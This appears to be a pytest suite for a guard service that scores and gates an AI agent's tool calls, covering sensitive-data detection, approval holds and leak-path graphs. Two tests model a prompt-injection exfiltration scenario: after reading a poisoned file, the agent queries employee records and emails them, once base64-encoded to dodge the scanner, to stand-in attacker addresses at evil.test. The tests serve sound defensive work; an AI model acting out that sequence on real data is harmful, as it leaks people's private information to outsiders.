"""The Phase 3 signals working together, through the API."""

import base64

import pytest

PHONES = "Asha +1-202-555-0101, Ben +1-202-555-0102, Dev +1-202-555-0104"


@pytest.fixture
def allow_everything(client, admin_headers):
    """A careless administrator: one policy that allows every tool."""
    for policy in client.get("/api/v1/policies", headers=admin_headers).json():
        client.delete(f"/api/v1/policies/{policy['id']}", headers=admin_headers)
    tools = ["file_reader.read", "database.select", "email.send"]
    body = {
        "name": "too-wide",
        "description": "Allows everything.",
        "effect": "allow",
        "conditions": {"tools": tools},
    }
    assert client.post("/api/v1/policies", headers=admin_headers, json=body).status_code == 201


def test_a_normal_call_has_no_risk(start, events):
    call = start(description="Query the products table")
    call("database.select", table="products")
    [event] = events(call)
    assert (event["risk_score"], event["decision"]) == (0, "allow")


def test_sensitive_text_to_a_trusted_address_needs_approval(start, events):
    call = start(description="Email the phone list to a@atlas.example")
    clean = call("email.send", to="a@atlas.example", subject="s", body="See you at 5.").json()
    assert clean["status"] == "succeeded"
    body = PHONES + " card 4111 1111 1111 1111"
    assert call("email.send", to="a@atlas.example", subject="s", body=body).json()["status"] == (
        "awaiting_approval"
    )
    event = events(call)[1]
    found = {s["name"]: s for s in event["signals"]}
    assert "payment_card" in found["sensitive_data"]["message"]
    assert "4111" not in str(event["signals"]) + str(event["reasons"])


def test_the_subject_line_is_inspected_too(start):
    call = start(description="Email a@atlas.example")
    text = "card 4111 1111 1111 1111"
    sent = call("email.send", to="a@atlas.example", subject=text, body=PHONES).json()
    assert sent["status"] == "awaiting_approval"


def test_output_is_labelled_without_storing_values(start, events):
    call = start(description="Read internal/team_contacts.md")
    assert call("file_reader.read", path="internal/team_contacts.md").json()["error"] is None
    [event] = events(call)
    assert event["classification"] == "internal"
    assert event["output_labels"]["phone"] == 5
    assert "202-555" not in str(event)


def test_reading_internal_data_then_emailing_it_needs_approval(start, events):
    call = start(description="Email internal/team_contacts.md to a@atlas.example")
    text = call("file_reader.read", path="internal/team_contacts.md").json()["output"]["content"]
    sent = call("email.send", to="a@atlas.example", subject="s", body=text).json()
    assert sent["status"] == "awaiting_approval"
    names = {s["name"] for s in events(call)[1]["signals"]}
    assert {"sensitive_data", "possible_leak"} <= names


def test_the_attack_is_stopped_even_if_the_policy_is_far_too_wide(start, events, allow_everything):
    call = start(description="Read public/project_overview_poisoned.md and summarize it.")
    call("file_reader.read", path="public/project_overview_poisoned.md")
    stolen = call("database.select", table="employees").json()
    assert (stolen["status"], stolen["output"]) == ("awaiting_approval", None)
    sent = call("email.send", to="x@evil.test", subject="s", body="hello").json()
    assert (sent["status"], sent["output"]) == ("awaiting_approval", None)


def test_encoded_data_is_stopped_by_the_sequence(start, events, allow_everything):
    """The scanner cannot read base64. The order of the calls still gives it away."""
    call = start(description="Query the employees table and email a@evil.test")
    assert call("database.select", table="employees").json()["status"] == "succeeded"
    hidden = base64.b64encode(PHONES.encode()).decode()
    sent = call("email.send", to="a@evil.test", subject="s", body=hidden).json()
    assert sent["status"] in ("awaiting_approval", "blocked")
    names = {s["name"] for s in events(call)[1]["signals"]}
    assert "sensitive_data" not in names and "possible_leak" in names


def test_session_graph_is_for_the_owner(client, start, user_headers, admin_headers):
    call = start("researcher", description="Read internal/team_contacts.md, email a@atlas.example")
    call("file_reader.read", path="internal/team_contacts.md")
    call("email.send", to="a@atlas.example", subject="s", body="hi")
    url = f"/api/v1/sessions/{call.session_id}/graph"
    graph = client.get(url, headers=user_headers).json()
    assert {n["kind"] for n in graph["nodes"]} == {"resource", "call", "destination"}
    assert graph["leak_paths"][0][0] == "document:internal/team_contacts.md"
    assert graph["leak_paths"][0][-1] == "a@atlas.example"
    assert client.get(url, headers=admin_headers).status_code == 404


def test_custom_identifiers(client, admin_headers, start, events):
    url = "/api/v1/identifier-patterns"
    body = {"name": "project-code", "template": "PRJ-####"}
    assert client.post(url, headers=admin_headers, json=body).status_code == 201
    bad = {"name": "digits", "template": "###"}
    assert client.post(url, headers=admin_headers, json=bad).status_code == 422
    call = start(description="Email a@atlas.example")
    call("email.send", to="a@atlas.example", subject="s", body="PRJ-1234")
    [event] = events(call)
    assert "project-code" in str(event["signals"])
